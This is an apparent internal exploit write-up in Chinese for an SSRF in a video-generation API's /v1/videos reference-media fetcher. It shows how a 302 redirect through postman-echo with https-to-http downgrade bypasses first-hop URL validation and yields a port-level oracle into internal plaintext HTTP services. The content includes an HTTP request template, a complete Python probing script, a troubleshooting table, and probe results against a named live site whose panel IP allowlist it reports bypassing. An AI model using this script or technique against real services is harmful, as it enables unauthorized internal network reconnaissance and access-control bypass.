# /v1/videos 参考素材抓取器：302 跨协议降级打明文 HTTP 内网（端口级 oracle）

## 1. 一句话

`POST /v1/videos` 的 `images[]`（同链路还有 `videos[]`/`audios[]`）由本站服务端同步抓取；
它的「仅公网 HTTPS + 内网 IP 字面量」校验**只校验首跳 URL 字符串**，实际抓取用的是会自动跟随
302 的 HTTP 客户端，且跟随过程**允许 https → http 协议降级**。
把首跳设成任意外部 302 跳转器、内层设成 `http://<内网IP>:<端口>/`，服务端就会以**自己**的身份
（非 loopback，通常是内网/云内出口）去请求一个只对公网 403 的明文 HTTP 服务。

实例效果：外部 12 个出口访问 `189.24.69.41:888`（宝塔面板）恒 `403 / 548B`；
经该降级打进去，服务端 4/4（累计 10/12，其余为抖动）拿到 2xx。**IP 白名单被绕过。**

## 2. 前置条件

1. 目标有可用凭证：dashboard JWT（`Authorization: Bearer <JWT>`）或任一有效 `sk-<REDACTED>`；
2. 账号配额 > 0（配额为 0 会在参数校验后即被拦，到不了抓取阶段）；
3. 选一个支持参考素材的模型；`resolution` 与 `ratio` 必须同时给，否则先报参数错；
4. 存在一个**会真的返回 302** 的外部跳转器（本实例用 `postman-echo.com/redirect-to`）；
5. 抓取器所在机器的出口必须是目标认可的来源（本例即「非 loopback 的内网出口」）。

## 3. 请求样板

```http
POST /v1/videos HTTP/1.1
Host: <target>
Authorization: Bearer <sk 或 JWT>
Content-Type: application/json

{"model":"<支持参考素材的模型>","prompt":"probe","seconds":5,
 "resolution":"720p","ratio":"720x1280",
 "images":["https://postman-echo.com/redirect-to?url=http%3A%2F%2F<内网IP>%3A<端口>%2F"]}
```

外层必须是 `https://`（首跳校验只看它），内层可以是 `http://`（降级发生在 302 之后）。

## 4. 判定：只看错误码，不看耗时

抓取器不回显抓到的字节，只有二元分支：

| 返回 | 含义 |
|---|---|
| `400 {"error":{"code":"reference_media_unavailable"}}`（"上传素材无法访问"） | **抓取失败**（连不上/非 2xx/TLS 失败） |
| `400 {"error":{"code":"aspect_ratio_unsupported"}}`（含 "上游返回：…不支持该画幅比例"） | **素材已过抓取阶段**，上游拿到内容后拒绝画幅 |
| `200 {"id":"task_...","status":"queued"}` | 素材已被接受并建任务 |
| `502 {"error":{"code":"generation_service_error"}}`（"无法连接上游服务（ETIMEDOUT…）"） | 素材已过抓取阶段，后续上游超时 |

一句话判据：**`reference_media_unavailable` = 没打通；其它三种 = 服务端已经拿到 2xx 响应。**

注意：`aspect_ratio_unsupported` 并不代表「目标返回了 HTML」，合法 PNG 直连也会出现该码；
它只能证明「素材阶段通过了」。

## 5. 实测分叉（www.v6k.top，36 条探针）

外层统一 `https://postman-echo.com/redirect-to?url=<urlencode(内层)>`。

| 内层目标 | 结果 | 判定 |
|---|---|---|
| `http://<宝塔IP>:888/` | 4/4 复测均 `aspect_ratio_unsupported` | 2xx，端口开且被白名单放行 |
| `http://<宝塔IP>:888/login` | 3/4 阳性（1 次抖动后重投转阳） | 同上 |
| `http://<宝塔IP>:888/zznotexist-1234` | `aspect_ratio_unsupported` | 不存在路径也 2xx → **无路径级 oracle** |
| `http://<宝塔IP>:888/site?action=GetSiteList` 等 4 个面板 API | 3 阳性 + 1 个 502 | 全 2xx，页面内容仍读不到 |
| `http://<宝塔IP>:80/` | `aspect_ratio_unsupported` | 80 也通 |
| `https://<宝塔IP>:888/` | `reference_media_unavailable` | 888 只跑明文，或 TLS 不通过 |
| `http://127.0.0.1:888/` | 9/9 全 `reference_media_unavailable` | 抓取器不在目标本机，loopback 是它自己 |
| `http://<宝塔IP>:8888/3000/5432/6379/3306/9000/9001/11211/8080/` | 全 `reference_media_unavailable` | 端口级 oracle 成立 |
| `https://postman-echo.com/redirect-to?url=https://httpbin.org/image/png` | `aspect_ratio_unsupported` | 302→https 正常跟随 |
| `https://postman-echo.com/redirect-to?url=https://example.com/nonexist-zz.png` | `reference_media_unavailable` | 302→404 正确判失败 |

外部基线：从 12 个公网出口直连 `http://<宝塔IP>:888/` 恒 `403`、响应体 548B。

## 6. 复现脚本

```python
import requests, urllib3, urllib.parse, json, time, os
urllib3.disable_warnings()

B   = "https://<target>"
K   = os.environ.get("SK", "<sk-...>")          # 或 dashboard JWT
M   = "<支持参考素材的模型>"
PX  = {"http": "http://<出口代理>", "https": "http://<出口代理>"}   # 无代理则置 None
UA  = "Mozilla/5.0"

def redirector(inner):
    return "https://postman-echo.com/redirect-to?url=" + urllib.parse.quote(inner, safe="")

def classify(status, body):
    if "reference_media_unavailable" in body: return "FETCH_FAIL"        # 没打通
    if "aspect_ratio_unsupported" in body:    return "PASSED_FETCH"      # 已拿到 2xx
    if "generation_service_error" in body:    return "PASSED_FETCH"      # 已拿到 2xx
    if status == 200 and '"id":"task_' in body: return "TASK_CREATED"
    if "仅支持公网" in body or "须为公网" in body: return "LITERAL_BLOCK"
    return "OTHER"

def probe(target_url, timeout=150):
    body = {"model": M, "prompt": "probe", "seconds": 5,
            "resolution": "720p", "ratio": "720x1280",
            "images": [target_url]}
    t0 = time.time()
    r = requests.post(B + "/v1/videos",
                      headers={"Authorization": "Bearer " + K,
                               "Content-Type": "application/json",
                               "User-Agent": UA},
                      json=body, proxies=PX, verify=False, timeout=timeout)
    return r.status_code, classify(r.status_code, r.text), round(time.time() - t0, 2), r.text[:300]

for inner in ["http://<内网IP>:888/",
              "http://<内网IP>:888/login",
              "http://<内网IP>:888/zznotexist-1234",
              "http://<内网IP>:8888/",
              "http://127.0.0.1:888/",
              "http://<内网IP>:80/"]:
    print(inner, probe(redirector(inner)))
    time.sleep(3)     # 串行、间隔 ≥3s，避免负缓存与风控
```

每个探针间隔 ≥3s；同一 URL 复测会命中负缓存而变快/变稳，判断抖动就换子路径或加随机 query。

## 7. 能拿到什么 / 拿不到什么

**能拿到**
- 内网明文 HTTP 端口的**通/不通**（端口级 oracle），且是服务端自身身份，天然绕过来源 IP 白名单；
- 目标能访问到但外部访问不到的整段内网（80/888 这类只跑明文的面）；
- 首跳 https 的校验可以被「外部跳转器 + 协议降级」整体绕开。

**拿不到**
- 抓到的字节：失败统一文案，无状态码/长度/内容透出；
- 路径级 oracle：宝塔 888 对 `/`、`/login`、不存在路径、面板 API 一律 2xx，路径差异无法区分；
- 面板内容：仍需宝塔 cookie/session，光有端口 oracle 不够。

## 8. 失败排查表

| 现象 | 原因 |
|---|---|
| 内层已被降级但仍 `reference_media_unavailable` | 目标端口没开 / 只跑 https / TLS 校验不过（抓取器校验证书） |
| 所有变体都 `reference_media_unavailable` | 用了 `httpbin.org/redirect-to`（本条实测表现为素材被丢弃）；换 `postman-echo.com/redirect-to` 并确认其真的回 302 |
| 一直 `LITERAL_BLOCK`（reference_media_missing / "仅支持公网"） | 首跳 URL 本身写成 http:// 或含 IP 字面量；首跳必须是 https 域名 |
| 一直 `invalid_request` | 缺 `resolution`/`ratio`、模型不支持素材、配额为 0 |
| 全 403/407/HTML 错误页 | 走了本机 HTTP 代理，加 `--noproxy '*'` / `Session.trust_env=False` |
| `aspect_ratio_unsupported` 被判成「内网存活」 | 该码只表示素材已过抓取阶段，必须配合「关闭端口同样返回不同码」的差分才有意义 |
| 用 `127.0.0.1`/`localhost` 当内网目标 | 抓取器在另一台机器，loopback 指向它自己；要填**被抓取器所在网段可达**的地址 |

## 9. 与既有知识库条目的关系（重要更正）

- 同端点字面层绕过见 `video-relay-v1-videos-reference-media-ssrf-literal-ip-filter`（DNS 域名/nip.io 穿字面校验）。
  **本条是另一条独立向量**：不靠地址解析，靠 302 跨协议降级，因此能打**只跑明文 HTTP** 的内网面，
  而那条明确写了「拿不到明文 HTTP 目标」。
- 既有负面条目 `new-api-定制分支-v1-videos-…-0.0.0.0-ipv6-…` 中「302 之后素材一律被丢弃」的结论
  **只对 `httpbin.org/redirect-to` 成立**，不能推广为「302 不可用」。本条用 `postman-echo.com/redirect-to`
  实测 302→https 与 302→http 均正常跟随。判定 302 是否可用时，必须同时投「302→合法 PNG」正向对照。
- 该负面条目中「被白名单放行的不是 127.0.0.1」也应更正为：被放行的是**抓取器自身的非 loopback 内网出口**，
  `127.0.0.1` 永远指向抓取器本机，与本例内网面无关。